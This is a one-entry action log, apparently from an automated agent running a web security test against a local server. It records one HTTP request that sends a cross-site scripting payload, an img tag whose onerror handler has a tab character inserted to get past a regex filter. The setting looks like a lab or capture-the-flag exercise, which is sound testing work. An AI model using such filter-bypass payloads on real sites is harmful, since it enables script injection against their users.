# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check if tab character inside event handler name breaks regex filter","directly_call_identifier":"bypass_tab_separator_img_onerror","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\u003cimg src=x onerror=al\t00000000000000000000000000000000ert('XSS')\u003e","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32785/page"}}
```

